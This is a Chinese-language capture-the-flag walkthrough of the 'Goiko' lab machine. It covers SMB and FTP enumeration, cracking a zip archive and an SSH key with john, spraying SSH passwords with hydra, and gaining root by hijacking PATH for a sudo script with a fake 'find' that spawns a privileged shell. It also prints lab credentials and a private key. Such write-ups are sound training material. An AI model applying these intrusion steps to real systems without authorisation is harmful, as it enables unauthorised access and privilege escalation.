# TheHackersLabs-Goiko

![image](assets/image-20261224185144-3neybq4.png)

# 信息搜集

## 端口扫描

```plaintext
┌──(root㉿kali)-[/home/kali/桌面]
└─# rustscan -a 10.200.71.54 -- -A
.----. .-. .-. .----..---.  .----. .---.   .--.  .-. .-.
| {}  }| { } |{ {__ {_   _}{ {__  /  ___} / {} \ |  `| |
| .-. \| {_} |.-._} } | |  .-._} }\     }/  /\  \| |\  |
`-' `-'`-----'`----'  `-'  `----'  `---' `-'  `-'`-' `-'
The Modern Day Port Scanner.
________________________________________
: http://discord.skerritt.blog         :
: https://github.com/RustScan/RustScan :
 --------------------------------------
Scanning ports: The virtual equivalent of knocking on doors.

[~] The config file is expected to be at "/root/.rustscan.toml"
[!] File limit is lower than default batch size. Consider upping with --ulimit. May cause harm to sensitive servers
[!] Your file limit is very small, which negatively impacts RustScan's speed. Use the Docker image, or up the Ulimit with '--ulimit 5000'. 
Open 10.200.71.54:22
Open 10.200.71.54:139
Open 10.200.71.54:445
Open 10.200.71.54:10021
[~] Starting Script(s)
[>] Running script "nmap -vvv -p {{port}} -{{ipversion}} {{ip}} -A" on ip 10.200.71.54
Depending on the complexity of the script, results may take some time to appear.
[~] Starting Nmap 7.99 ( https://nmap.org ) at 2026-12-24 05:46 -0500
NSE: Loaded 158 scripts for scanning.
NSE: Script Pre-scanning.
NSE: Starting runlevel 1 (of 3) scan.
Initiating NSE at 05:46
Completed NSE at 05:46, 0.00s elapsed
NSE: Starting runlevel 2 (of 3) scan.
Initiating NSE at 05:46
Completed NSE at 05:46, 0.00s elapsed
NSE: Starting runlevel 3 (of 3) scan.
Initiating NSE at 05:46
Completed NSE at 05:46, 0.00s elapsed
Initiating ARP Ping Scan at 05:46
Scanning 10.200.71.54 [1 port]
Completed ARP Ping Scan at 05:46, 0.07s elapsed (1 total hosts)
Initiating Parallel DNS resolution of 1 host. at 05:46
Completed Parallel DNS resolution of 1 host. at 05:46, 2.50s elapsed
DNS resolution of 1 IPs took 2.51s. Mode: Async [#: 2, OK: 0, NX: 1, DR: 0, SF: 0, TR: 3, CN: 0]
Initiating SYN Stealth Scan at 05:46
Scanning 10.200.71.54 [4 ports]
Discovered open port 139/tcp on 10.200.71.54
Discovered open port 22/tcp on 10.200.71.54
Discovered open port 445/tcp on 10.200.71.54
Discovered open port 10021/tcp on 10.200.71.54
Completed SYN Stealth Scan at 05:46, 0.04s elapsed (4 total ports)
Initiating Service scan at 05:46
Scanning 4 services on 10.200.71.54
Completed Service scan at 05:47, 41.09s elapsed (4 services on 1 host)
Initiating OS detection (try #1) against 10.200.71.54
NSE: Script scanning 10.200.71.54.
NSE: Starting runlevel 1 (of 3) scan.
Initiating NSE at 05:47
Completed NSE at 05:47, 2.92s elapsed
NSE: Starting runlevel 2 (of 3) scan.
Initiating NSE at 05:47
Completed NSE at 05:47, 0.06s elapsed
NSE: Starting runlevel 3 (of 3) scan.
Initiating NSE at 05:47
Completed NSE at 05:47, 0.00s elapsed
Nmap scan report for 10.200.71.54
Host is up, received arp-response (0.0017s latency).
Scanned at 2026-12-24 05:46:44 EST for 45s

PORT      STATE SERVICE     REASON         VERSION
22/tcp    open  ssh         syn-ack ttl 64 OpenSSH 9.2p1 Debian 2+deb12u2 (protocol 2.0)
| ssh-hostkey: 
|   256 e6:e0:15:63:c4:74:9e:04:7c:95:44:d5:45:c2:b4:4a (ECDSA)
| ecdsa-sha2-nistp256 AAAAE2VjZHNhLXNoYTItbmlzdHAyNTYAAAAIbmlzdHAyNTYAAABBBFXCIDsKXRDCiufvMhw2Ev7OFoULW8RdIwDqUqSoppFG8twYgmEGYbrVegZIl29Nn+fEctMV2LKDtWWe4GIE5+I=
|   256 44:02:f3:25:5d:f0:b2:f3:2b:71:a3:08:dd:4f:37:72 (ED25519)
|_ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAICEpO8Gb6cQYi4e0TOd7w9AuKPgoXom8ibTOIBlikdEe
139/tcp   open  netbios-ssn syn-ack ttl 64 Samba smbd 4
445/tcp   open  netbios-ssn syn-ack ttl 64 Samba smbd 4
10021/tcp open  ftp         syn-ack ttl 64 vsftpd 2.0.8 or later
MAC Address: 00:0C:29:87:C8:B2 (VMware)
Warning: OSScan results may be unreliable because we could not find at least 1 open and 1 closed port
Device type: general purpose|router
Running: Linux 4.X|5.X, MikroTik RouterOS 7.X
OS CPE: cpe:/o:linux:linux_kernel:4 cpe:/o:linux:linux_kernel:5 cpe:/o:mikrotik:routeros:7 cpe:/o:linux:linux_kernel:5.6.3
OS details: Linux 4.15 - 5.19, OpenWrt 21.02 (Linux 5.4), MikroTik RouterOS 7.2 - 7.5 (Linux 5.6.3)
TCP/IP fingerprint:
OS:SCAN(V=7.99%E=4%D=12/24%OT=22%CT=%CU=36844%PV=Y%DS=1%DC=D%G=N%M=000C29%T
OS:M=6B2CF841%P=x86_64-pc-linux-gnu)SEQ(SP=103%GCD=1%ISR=10E%TI=Z%CI=Z%II=I
OS:%TS=A)OPS(O1=M5B4ST11NW7%O2=M5B4ST11NW7%O3=M5B4NNT11NW7%O4=M5B4ST11NW7%O
OS:5=M5B4ST11NW7%O6=M5B4ST11)WIN(W1=FE88%W2=FE88%W3=FE88%W4=FE88%W5=FE88%W6
OS:=FE88)ECN(R=Y%DF=Y%T=41%W=FAF0%O=M5B4NNSNW7%CC=Y%Q=)T1(R=Y%DF=Y%T=41%S=O
OS:%A=S+%F=AS%RD=0%Q=)T2(R=N)T3(R=N)T4(R=Y%DF=Y%T=41%W=0%S=A%A=Z%F=R%O=%RD=
OS:0%Q=)T5(R=Y%DF=Y%T=41%W=0%S=Z%A=S+%F=AR%O=%RD=0%Q=)T6(R=Y%DF=Y%T=41%W=0%
OS:S=A%A=Z%F=R%O=%RD=0%Q=)T7(R=Y%DF=Y%T=41%W=0%S=Z%A=S+%F=AR%O=%RD=0%Q=)U1(
OS:R=Y%DF=N%T=41%IPL=164%UN=0%RIPL=G%RID=G%RIPCK=G%RUCK=G%RUD=G)IE(R=Y%DFI=
OS:N%T=41%CD=S)

Uptime guess: 39.239 days (since Sun Nov 15 00:03:39 2026)
Network Distance: 1 hop
TCP Sequence Prediction: Difficulty=259 (Good luck!)
IP ID Sequence Generation: All zeros
Service Info: OS: Linux; CPE: cpe:/o:linux:linux_kernel

Host script results:
| smb2-time: 
|   date: 2026-12-24T10:47:55
|_  start_date: N/A
| smb2-security-mode: 
|   3.1.1: 
|_    Message signing enabled but not required
| nbstat: NetBIOS name: VENTURA, NetBIOS user: <unknown>, NetBIOS MAC: <unknown> (unknown)
| Names:
|   VENTURA<00>          Flags: <unique><active>
|   VENTURA<03>          Flags: <unique><active>
|   VENTURA<20>          Flags: <unique><active>
|   WORKGROUP<00>        Flags: <group><active>
|   WORKGROUP<1e>        Flags: <group><active>
| Statistics:
|   00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00
|   00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00
|_  00 00 00 00 00 00 00 00 00 00 00 00 00 00
| p2p-conficker: 
|   Checking for Conficker.C or higher...
|   Check 1 (port 51619/tcp): CLEAN (Couldn't connect)
|   Check 2 (port 27447/tcp): CLEAN (Couldn't connect)
|   Check 3 (port 36415/udp): CLEAN (Failed to receive data)
|   Check 4 (port 12379/udp): CLEAN (Failed to receive data)
|_  0/4 checks are positive: Host is CLEAN or ports are blocked
|_clock-skew: 28s

TRACEROUTE
HOP RTT     ADDRESS
1   1.71 ms 10.200.71.54

NSE: Script Post-scanning.
NSE: Starting runlevel 1 (of 3) scan.
Initiating NSE at 05:47
Completed NSE at 05:47, 0.00s elapsed
NSE: Starting runlevel 2 (of 3) scan.
Initiating NSE at 05:47
Completed NSE at 05:47, 0.00s elapsed
NSE: Starting runlevel 3 (of 3) scan.
Initiating NSE at 05:47
Completed NSE at 05:47, 0.00s elapsed
Read data files from: /usr/share/nmap
OS and Service detection performed. Please report any incorrect results at https://nmap.org/submit/ .
Nmap done: 1 IP address (1 host up) scanned in 48.54 seconds
           Raw packets sent: 28 (2.042KB) | Rcvd: 19 (1.454KB)
```

- 22/ssh
- 139/smb
- 445/smb
- 10021/ftp

# smb枚举

smb允许匿名登录，且暴露了多个共享目录

```plaintext
┌──(root㉿kali)-[/home/kali/桌面]
└─# smbclient -L  //10.200.71.54 -N  

        Sharename       Type      Comment
        ---------       ----      -------
        print$          Disk      Printer Drivers
        food            Disk      Food
        dessert         Disk      Dessert
        menu            Disk      Menu
        IPC$            IPC       IPC Service (Samba 4.17.12-Debian)
        nobody          Disk      Home Directories
Reconnecting with SMB1 for workgroup listing.
smbXcli_negprot_smb1_done: No compatible protocol selected by server.
Protocol negotiation to server 10.200.71.54 (for a protocol between LANMAN1 and NT1) failed: NT_STATUS_INVALID_NETWORK_RESPONSE
Unable to connect with SMB1 -- no workgroup available

```

进行这些共享目录后把文件都下载下来

```plaintext
┌──(kali㉿kali)-[/tmp]
└─$ smbclient //10.200.71.54/food -N
Try "help" to get a list of possible commands.
smb: \> ls
  .                                   D        0  Wed May 15 04:56:53 2024
  ..                                  D        0  Sat Jun  8 03:14:41 2024
  creds.txt                           N      166  Wed May 15 04:56:49 2024

                163042124 blocks of size 1024. 148838904 blocks available
smb: \> get creds.txt 
getting file \creds.txt of size 166 as creds.txt (20.3 KiloBytes/sec) (average 20.3 KiloBytes/sec)
smb: \> ^C
                                                                                                                                                                                                                                                              
┌──(kali㉿kali)-[/tmp]
└─$ cat creds.txt                      
- ENGLISH = If you think it's that easy, we're in trouble.

- CASTELLANO = Si crees que es tan facil vamos mal.

- CATALA = Si creus que es tan facil anem malament.
                                                                                                                                                                                                                                                              
┌──(kali㉿kali)-[/tmp]
└─$ smbclient //10.200.71.54/dessert -N
Try "help" to get a list of possible commands.
smb: \> ls
  .                                   D        0  Wed May 15 05:05:26 2024
  ..                                  D        0  Sat Jun  8 03:14:41 2024
  comida.txt                          N      358  Wed May 15 05:05:26 2024
  cafe.txt                            N      251  Wed May 15 05:01:05 2024
  creds.txt                           N       31  Wed May 15 05:02:15 2024

                163042124 blocks of size 1024. 148838904 blocks available
smb: \> get comida.txt 
getting file \comida.txt of size 358 as comida.txt (174.8 KiloBytes/sec) (average 174.8 KiloBytes/sec)
smb: \> get cafe.txt 
getting file \cafe.txt of size 251 as cafe.txt (81.7 KiloBytes/sec) (average 118.9 KiloBytes/sec)
smb: \> get creds.txt 
getting file \creds.txt of size 31 as creds.txt (10.1 KiloBytes/sec) (average 78.1 KiloBytes/sec)
smb: \> exit
                                                                                                                                                                                                                                                              
┌──(kali㉿kali)-[/tmp]
└─$ cat comida.txt 
- ENGLISH = I like the tall, strong guy at the table, I'm going to take him the cheeseburger so I can talk to him.

- CASTELLANO = Me gusta el chico alto y fuerte de la mesa, le voy a llevar la hamburguesa con queso para poder hablar con el.

- CATALA = M'agrada el noi alt i fort de la taula, li portare l'hamburguesa amb formatge per poder parlar amb ell.
                                                                                                                                                                                                                                                              
┌──(kali㉿kali)-[/tmp]
└─$ cat cafe.txt  
- ENGLISH = I'm going to take the coffee without milk to the idiot turkey outside.

- CASTELLANO = Al idiota del pavo este de fuera le voy a llevar el cafe sin leche.

- CATALA = A l'idiota del gall dindi aquest de fora li portare el cafe sense llet.
                                                                                                                                                                                                                                                              
┌──(kali㉿kali)-[/tmp]
└─$ cat creds.txt 
user = m.....

Look better :)

                                                                                                                                                                                                                                                              
┌──(kali㉿kali)-[/tmp]
└─$ smbclient //10.200.71.54/munu -N   
tree connect failed: NT_STATUS_BAD_NETWORK_NAME
                                                                                                                                                                                                                                                              
┌──(kali㉿kali)-[/tmp]
└─$ smbclient //10.200.71.54/menu -N
Try "help" to get a list of possible commands.
smb: \> ls
  .                                   D        0  Wed May 15 04:59:21 2024
  ..                                  D        0  Sat Jun  8 03:14:41 2024
  .cafesinleche                       H       40  Thu Apr 25 16:18:58 2024
  goiko.txt                           N      193  Wed May 15 04:55:21 2024

                163042124 blocks of size 1024. 148838900 blocks available
smb: \> get goiko.txt 
getting file \goiko.txt of size 193 as goiko.txt (62.8 KiloBytes/sec) (average 62.8 KiloBytes/sec)
smb: \> get .cafesinleche 
getting file \.cafesinleche of size 40 as .cafesinleche (19.5 KiloBytes/sec) (average 45.5 KiloBytes/sec)
smb: \> exit

┌──(kali㉿kali)-[/tmp]
└─$ cat .cafesinleche 
user = marmai
pass = EspabilaSantiaga69
```

# ⁠​`ftp`枚举

`.cafesinleche`​暴露了凭证，可能是​`ssh`​或者​`ftp`​，​`ftp`的登录后下载下来一个压缩包

```plaintext
┌──(kali㉿kali)-[/tmp]
└─$ ftp 10.200.71.54 10021
Connected to 10.200.71.54.
220 El gurpreet estuvo por aqui...
Name (10.200.71.54:kali): marmai
331 Please specify the password.
Password: 
230 Login successful.
Remote system type is UNIX.
Using binary mode to transfer files.
ftp> ls
229 Entering Extended Passive Mode (|||45729|)
150 Here comes the directory listing.
-rw-r--r--    1 0        0            2406 Apr 25  2024 BurgerWithoutCheese.zip
226 Directory send OK.
ftp> get BurgerWithoutCheese.zip
local: BurgerWithoutCheese.zip remote: BurgerWithoutCheese.zip
229 Entering Extended Passive Mode (|||63259|)
150 Opening BINARY mode data connection for BurgerWithoutCheese.zip (2406 bytes).
100% |*********************************************************************************************************************************************************************|  2406       52.14 MiB/s    00:00 ETA
226 Transfer complete.
2406 bytes received in 00:00 (4.75 MiB/s)
ftp> 
```

‍

# ⁠ssh枚举

解压需要密码，用​`john`​爆破，得到​`ssh`的密钥和用户

```plaintext
┌──(kali㉿kali)-[/tmp]
└─$ unzip BurgerWithoutCheese.zip            
Archive:  BurgerWithoutCheese.zip
[BurgerWithoutCheese.zip] id_rsa password: 
password incorrect--reenter:                                                                                                                                                                                                                                                                                                                              
┌──(kali㉿kali)-[/tmp]
└─$ zip2john BurgerWithoutCheese.zip > pass.txt
ver 2.0 efh 5455 efh 7875 BurgerWithoutCheese.zip/id_rsa PKZIP Encr: TS_chk, cmplen=2027, decmplen=2655, crc=5A090028 ts=90B9 cs=90b9 type=8
ver 1.0 efh 5455 efh 7875 ** 2b ** BurgerWithoutCheese.zip/users PKZIP Encr: TS_chk, cmplen=47, decmplen=35, crc=8254F58A ts=90C5 cs=90c5 type=0
NOTE: It is assumed that all files in each archive have the same password.
If that is not the case, the hash may be uncrackable. To avoid this, use
option -o to pick a file at a time.
                                                                                                                                                                                                                                                                                                                             
┌──(kali㉿kali)-[/tmp]
└─$ john pass.txt --wordlist=/usr/share/wordlists/rockyou.txt
Using default input encoding: UTF-8
Loaded 1 password hash (PKZIP [32/64])
Will run 6 OpenMP threads
Press 'q' or Ctrl-C to abort, almost any other key for status
princess95       (BurgerWithoutCheese.zip)     
1g 0:00:00:00 DONE (2026-12-24 20:10) 20.00g/s 491520p/s 491520c/s 491520C/s havana..280789
Use the "--show" option to display all of the cracked passwords reliably
Session completed. 
                                                                                                                                                                                                                                                                                                                             
┌──(kali㉿kali)-[/tmp]
└─$ unzip BurgerWithoutCheese.zip 
Archive:  BurgerWithoutCheese.zip
[BurgerWithoutCheese.zip] id_rsa password: 
  inflating: id_rsa                  
 extracting: users                   
                                                                                                                                                                                                                                                                                                                             
                                                                                                                                                                                                                                                                                                                             
┌──(kali㉿kali)-[/tmp]
└─$ cat users        
nika
caroline
gurpreet
santi
marsu
                                                                                                                                                                                                                                                                                                                             
┌──(kali㉿kali)-[/tmp]
└─$ cat id_rsa
-----BEGIN OPENSSH PRIVATE KEY-----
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
1FqpsI/n8X/fIuOY44S5tnyvb/Q=
-----END OPENSSH PRIVATE KEY-----
                                                                                                                                                                                                                  

```

再爆破​`ssh`​后,成功获得​`gurpreet`的凭据

```plaintext
┌──(kali㉿kali)-[/tmp]
└─$ ssh2john id_rsa > id_rsa.txt
                                                                                                                                                                                                                  
┌──(kali㉿kali)-[/tmp]
└─$ john id_rsa.txt --wordlist=/usr/share/wordlists/rockyou.txt
Using default input encoding: UTF-8
Loaded 1 password hash (SSH, SSH private key [RSA/DSA/EC/OPENSSH 32/64])
Cost 1 (KDF/cipher [0=MD5/AES 1=MD5/3DES 2=Bcrypt/AES]) is 2 for all loaded hashes
Cost 2 (iteration count) is 16 for all loaded hashes
Will run 6 OpenMP threads
Press 'q' or Ctrl-C to abort, almost any other key for status
babygirl         (id_rsa)     
1g 0:00:00:00 DONE (2026-12-24 20:12) 1.149g/s 55.17p/s 55.17c/s 55.17C/s 123456..1234567890
Use the "--show" option to display all of the cracked passwords reliably
Session completed. 
                                                                                                                                                                                                                  
┌──(kali㉿kali)-[/tmp]
└─$ hydra -L users -p babygirl ssh://10.200.71.54 
Hydra v9.7 (c) 2023 by van Hauser/THC & David Maciejak - Please do not use in military or secret service organizations, or for illegal purposes (this is non-binding, these *** ignore laws and ethics anyway).

Hydra (https://github.com/vanhauser-thc/thc-hydra) starting at 2026-12-24 20:13:44
[WARNING] Many SSH configurations limit the number of parallel tasks, it is recommended to reduce the tasks: use -t 4
[DATA] max 5 tasks per 1 server, overall 5 tasks, 5 login tries (l:5/p:1), ~1 try per task
[DATA] attacking ssh://10.200.71.54:22/
[22][ssh] host: 10.200.71.54   login: gurpreet   password: babygirl
1 of 1 target successfully completed, 1 valid password found
Hydra (https://github.com/vanhauser-thc/thc-hydra) finished at 2026-12-24 20:13:47
```

# 权限提升

home 目录下 nota 文件给了提示，说数据库配置密码很简单

```plaintext
gurpreet@ventura:~$ cat nota 
- ENGLISH = The database has very simple hashes, please configure it well. 

- CASTELLANO = La base de datos tiene hashes muy sencillos, por favor configuralo bien.

- CATALA = La base de dades te hashes molt senzills, si us plau configura be.

```

尝试登录数据库

```plaintext
gurpreet@ventura:~$ mysql -ugurpreet -p
Enter password: 
Welcome to the MariaDB monitor.  Commands end with ; or \g.
Your MariaDB connection id is 32
Server version: 10.11.6-MariaDB-0+deb12u1 Debian 12

Copyright (c) 2000, 2018, Oracle, MariaDB Corporation Ab and others.

Type 'help;' or '\h' for help. Type '\c' to clear the current input statement.

MariaDB [(none)]> show databases;
+--------------------+
| Database           |
+--------------------+
| ceti               |
| information_schema |
| mysql              |
| performance_schema |
| secta              |
| sys                |
+--------------------+
6 rows in set (0.004 sec)

MariaDB [(none)]> use ceti;
Reading table information for completion of table and column names
You can turn off this feature to get a quicker startup with -A

Database changed
MariaDB [ceti]> show tables;
+----------------+
| Tables_in_ceti |
+----------------+
| alumnos        |
| profesores     |
+----------------+
2 rows in set (0.000 sec)

MariaDB [ceti]> select * from alumous;
ERROR 1146 (42S02): Table 'ceti.alumous' doesn't exist
MariaDB [ceti]> select * from aliumnos;
ERROR 1146 (42S02): Table 'ceti.aliumnos' doesn't exist
MariaDB [ceti]> select * from alumnos;
Empty set (0.000 sec)

MariaDB [ceti]> select * from profesores;
Empty set (0.000 sec)

MariaDB [ceti]> use secta;
Reading table information for completion of table and column names
You can turn off this feature to get a quicker startup with -A

Database changed
MariaDB [secta]> show tables;
+-----------------+
| Tables_in_secta |
+-----------------+
| integrantes     |
+-----------------+
1 row in set (0.000 sec)

MariaDB [secta]> select * from integrantes;
+----+---------+----------------------------------+
| id | name    | password                         |
+----+---------+----------------------------------+
|  1 | carline | 703ff9a12582b2aaaa3fe7f89bb976c8 |
|  2 | nika    | c6f606a6b6a30cbaa428131d4c074787 |
+----+---------+----------------------------------+
2 rows in set (0.001 sec)

MariaDB [secta]> 

```

## gurpree -> nike

得到，carline nika   的凭证，但是密码应该是md5加密的，尝试解密一下这两个密码

![image](assets/image-20261225093343-oczo3k0.png)

‍

只有 carline 的凭据能解密，不过 carline 的凭据登录不上，换成 nika 成功登录

```plaintext
gurpreet@ventura:~$ ssh carline@10.200.71.54
The authenticity of host '10.200.71.54 (10.200.71.54)' can't be established.
ED25519 key fingerprint is SHA256:O9L129ILz+QPam4Ko5ko5vJrQMtRLZA/GMVooJ562B8.
This key is not known by any other names.
Are you sure you want to continue connecting (yes/no/[fingerprint])? yes
Warning: Permanently added '10.200.71.54' (ED25519) to the list of known hosts.
carline@10.200.71.54's password: 
Permission denied, please try again.
carline@10.200.71.54's password: 

gurpreet@ventura:~$ ssh nika@10.200.71.54
nika@10.200.71.54's password: 
Linux ventura 6.1.0-20-amd64 #1 SMP PREEMPT_DYNAMIC Debian 6.1.85-1 (2024-04-11) x86_64

The programs included with the Debian GNU/Linux system are free software;
the exact distribution terms for each program are described in the
individual files in /usr/share/doc/*/copyright.

Debian GNU/Linux comes with ABSOLUTELY NO WARRANTY, to the extent
permitted by applicable law.
nika@ventura:~$ 

```

## nike -> root

任意用户都可以设置 PATH 并执行脚本/opt/porno/watchporn.sh

```plaintext
nika@ventura:~$ sudo -l
Matching Defaults entries for nika on ventura:
    env_reset, mail_badpass, secure_path=/usr/local/sbin\:/usr/local/bin\:/usr/sbin\:/usr/bin\:/sbin\:/bin, use_pty

User nika may run the following commands on ventura:
    (ALL) SETENV: NOPASSWD: /opt/porno/watchporn.sh
nika@ventura:~$ cat /opt/porno/watchporn.sh 
#!/bin/bash
learningbash="Hello World"
echo $learningbash

find source_images -type f -name '*.jpg' -exec chown root:root {} \:
nika@ventura:~$
```

‍

## **PATH 劫持**

find 没有指定绝对路径，可以给find设置path变量到我们构造的恶意脚本

脚本调用 ​`find` 时，实际执行我们伪造的程序，从而启动一个保留特权的 Bash Shell

```plaintext
nika@ventura:~$ mkdir -p /tmp/pwn
nika@ventura:~$ nano /tmp/pwn/find
nika@ventura:~$ chmod +x /tmp/pwn/find
nika@ventura:~$ cat +x /tmp/pwn/find
cat: +x: No such file or directory
#!/bin/bash
/bin/bash -p
nika@ventura:~$ cat  /tmp/pwn/find
#!/bin/bash
/bin/bash -p
```

指定 path 变量，劫持find

```plaintext
nika@ventura:/opt/porno$ sudo PATH=/tmp/pwn:$PATH /opt/porno/watchporn.sh 
Hello World
root@ventura:/opt/porno# whoami
root
root@ventura:/opt/porno# cat /root/root.txt
gsfds67adsrfs63bnfdmvfsi83
root@ventura:/opt/porno# 
```
